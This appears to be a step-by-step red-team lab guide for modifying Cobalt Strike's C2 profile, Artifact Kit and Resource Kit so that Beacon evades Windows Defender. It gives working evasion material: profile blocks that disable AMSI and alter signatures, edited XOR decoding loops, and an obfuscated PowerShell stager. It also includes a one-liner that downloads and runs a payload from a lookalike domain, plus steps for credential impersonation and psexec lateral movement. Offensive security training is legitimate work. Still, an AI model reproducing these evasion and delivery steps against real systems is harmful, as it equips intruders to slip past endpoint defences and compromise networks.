!INSTRUCTIONS[](https://raw.githubusercontent.com/ZeroPointSecurity/LabContent/refs/heads/main/header.md)

# Introduction

Hello @lab.User.FirstName @lab.User.LastName.

The objective for this lab is to modify Cobalt Strike's artifacts, resources and C2 profile, to make Beacon more resilient against Windows Defender.

Log into @lab.VirtualMachine(attacker-desktop).SelectLink with the password +++@lab.VirtualMachine(attacker-desktop).Password+++.

===

# Malleable C2

1. [ ] Open a new PowerShell window in Terminal.
1. [ ] SSH into the team server VM.
  1. +++ssh attacker@10.0.0.5+++
  2. The password is +++Passw0rd!+++.

1. [ ] Move into the profiles directory.
  1. +++cd /opt/cobaltstrike/profiles+++

1. [ ] Open *default.profile* in a text editor (e.g. vim or nano).
1. [ ] Add the following stage block:

    ```Profile-nocolor
    stage {
        set userwx "false";
        set cleanup "true";
        set copy_pe_header "false";
        set module_x64 "Hydrogen.dll";

        transform-x64 {
            strrep "beacon.x64.dll" "bacon.x64.dll";
            strrep "%02d/%02d/%02d" "%02d/%02d/%04d";
            strrep "%s as %s\\\\%s: %d" "%s - %s\\\\%s: %d";
            strrep "%02d/%02d/%02d %02d:%02d:%02d" "%02d-%02d-%02d %02d:%02d:%02d";
            strrep "\\x48\\x89\\x5C\\x24\\x08\\x57\\x48\\x83\\xEC\\x20\\x48\\x8B\\x59\\x10\\x48\\x8B\\xF9\\x48\\x8B\\x49\\x08\\xFF\\x17\\x33\\xD2\\x41\\xB8\\x00\\x80\\x00\\x00" "\\x48\\x89\\x5C\\x24\\x08\\x57\\x48\\x83\\xEC\\x20\\x48\\x8B\\x59\\x10\\x48\\x8B\\xF9\\x48\\x8B\\x49\\x08\\xFF\\x17\\x33\\xD2\\x41\\xB8\\x01\\x80\\x00\\x00";
        }
    }
    ```

1. [ ] Add the following post-ex block:

    ```Profile-nocolor
    post-ex {
        set spawnto_x64 "%windir%\\\\sysnative\\\\werfault.exe";
        set cleanup "true";
        set pipename "dotnet-diagnostic-#####, ########-####-####-####-############";
        set thread_hint "ntdll.dll!RtlUserThreadStart+0x2c";
        set amsi_disable "true";
    
        transform-x64 {
            strrep "This program cannot be run in DOS mode." "This is totally not a PE.";
            strrepex "PowerPick" "CLRCreateInstance failed w/hr 0x%08lx" "CLRCreateInstance failed: 0x%08lx";
            strrepex "PowerPick" "Failed to get default AppDomain w/hr 0x%08lx" "Failed to get default AppDomain: 0x%08lx";
            strrepex "ExecuteAssembly" "Invoke_3 on EntryPoint failed." "Unhandled exception.";
            strrepex "ExecuteAssembly" "Failed to load the assembly w/hr 0x%08lx" "Failed to load the assembly: 0x%08lx";
        }
    }
    ```

1. [ ] Add the following process-inject block:

    ```Profile-nocolor
    process-inject {
        set allocator "VirtualAllocEx";
        set bof_allocator "VirtualAlloc";
        set bof_reuse_memory "true";
        set min_alloc "8192";
        set startrwx "false";
        set userwx "false";

        execute {
            CreateThread "ntdll.dll!RtlUserThreadStart+0x2c";
            NtQueueApcThread-s;
            NtQueueApcThread;
            SetThreadContext;
        }
    }
    ```

1. [ ] Save the changes.
1. [ ] Restart the team server.
  1. +++sudo /usr/bin/docker restart cobaltstrike-cs-1+++

	> [!HINT] If the container fails to restart properly use +++sudo /usr/bin/docker logs cobaltstrike-cs-1+++ to see the profile errors.

===

# Artifact Kit

1. [ ] Launch Visual Studio Code.
1. [ ] Go to **File > Open Folder** and select *C:\Tools\cobaltstrike\arsenal-kit\kits\artifact*.
1. [ ] Navigate to *src-common* and open *patch.c*.
1. [ ] Scroll to line ~45 and modify the *for* loop.  This is for the svc exe payloads.

    ```c
    x = length;
    while ( x-- ) {
      * ( ( char * ) buffer + x) = * ( ( char * ) buffer + x ) ^ key [ x % 8 ];
    }
    ```

1. [ ] Scroll to line ~116 and modify the other *for* loop.  This is for the normal exe payloads.

    ```c
    int x = length;
    while ( x-- ) {
      * ( ( char * ) ptr + x ) = * ( ( char * ) buffer + x ) ^ key [ x % 8 ];
    }
    ```

1. [ ] Save the changes (**File > Save**) and close the folder (**File > Close Folder**).
1. [ ] On the Windows taskbar, right-click on the Terminal icon and launch Ubuntu WSL.
1. [ ] Change the working directory.
  1. +++cd /mnt/c/Tools/cobaltstrike/arsenal-kit/kits/artifact+++

1. [ ] Run **build.sh** to build the new artifacts.

    ```Terminal-nocolor
    ./build.sh mailslot VirtualAlloc 351363 0 false false none /mnt/c/Tools/cobaltstrike/custom-artifacts
    ```

1. [ ] Load the Aggressor Script.
    1. Open the Cobalt Strike client.
    2. Go to **Cobalt Strike > Script Manager**.
    3. Click **Load**.
    4. Navigate to *C:\Tools\cobaltstrike\custom-artifacts\mailslot* and select *artifact.cna*.

===

# Resource Kit

1. [ ] If not already open from the previous task, launch Ubuntu WSL from the Windows Terminal.
1. [ ] Change the working directory.
  1. +++cd /mnt/c/Tools/cobaltstrike/arsenal-kit/kits/resource+++

1. [ ] Run **build.sh** to copy the resource templates.
  1. +++./build.sh /mnt/c/Tools/cobaltstrike/custom-resources+++

1. [ ] If not already open from the previous task, launch Visual Studio Code.
1. [ ] Go to **File > Open Folder** and select *C:\Tools\cobaltstrike\custom-resources*.
1. [ ] Select **template.x64.ps1**.

1. [ ] Scroll to line 5 and replace `.Equals('System.dll')` with `.Equals('Sys'+'tem.dll')`.
1. [ ] Scroll to line 32 and replace it with:

    ```powershell
    $var_wpm = [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer((func_get_proc_address kernel32.dll WriteProcessMemory), (func_get_delegate_type @([IntPtr], [IntPtr], [Byte[]], [UInt32], [IntPtr]) ([Bool])))
    $ok = $var_wpm.Invoke([IntPtr]::New(-1), $var_buffer, $v_code, $v_code.Count, [IntPtr]::Zero)
    ```

1. [ ] Save the changes (**File > Save**).
1. [ ] Select **compress.ps1**.
1. [ ] Use Invoke-Obfuscation to create a unique obfuscated version, or try the following:

    ```PowerShell
    SET-itEm  VarIABLe:WyizE ([tyPe]('conVE'+'Rt') ) ;  seT-variAbLe  0eXs  (  [tYpe]('iO.'+'COmp'+'Re'+'S'+'SiON.C'+'oM'+'P'+'ResSIonM'+'oDE')) ; ${s}=nEW-o`Bj`eCt IO.`MemO`Ry`St`REAM(, (VAriABle wYIze -val  )::"FR`omB`AsE64s`TriNG"("%%DATA%%"));i`EX (ne`w-`o`BJECT i`o.sTr`EAmRe`ADEr(NEw-`O`BJe`CT IO.CO`mPrESSi`oN.`gzI`pS`Tream(${s}, ( vAriable  0ExS).vALUE::"Dec`om`Press")))."RE`AdT`OEnd"();
    ```

1. [ ] Save the changes (**File > Save**).
1. [ ] Open the Cobalt Strike client and load **resources.cna** from *C:\Tools\cobaltstrike\custom-resources*.

===

# Testing

1. [ ] Host a 64-bit PowerShell payload.
  1. Go to **Attacks > Scripted Web Delivery**
  2. Select the **http** listener.
  3. Click **Launch**.

1. [ ] Switch to @lab.VirtualMachine(lon-wkstn-1).SelectLink and login with +++@lab.VirtualMachine(lon-wkstn-1).Password+++.
1. [ ] Open a PowerShell window.
1. [ ] Download and invoke the PowerShell payload.

    ```PowerShell
    iex (new-object net.webclient).downloadstring("http://www.bleepincomputer.com/a")
    ```

1. [ ] Switch back to @lab.VirtualMachine(attacker-desktop).SelectLink and a new Beacon should be checking in.
1. [ ] From the new Beacon, impersonate a local admin to *lon-ws-1*.
  1. +++make_token CONTOSO\rsteel Passw0rd!+++

1. [ ] Change the spawnto for the service payload.
  1. +++ak-settings spawnto_x64 C:\Windows\System32\svchost.exe+++

1. [ ] Move laterally to *lon-ws-1*.
  1. +++jump psexec64 lon-ws-1 smb+++

<br />

> [!KNOWLEDGE] In this lab, you have bypasses Windows Defender by modifying Cobalt Strike's default artifacts, resources, and post-exploitation behaviours.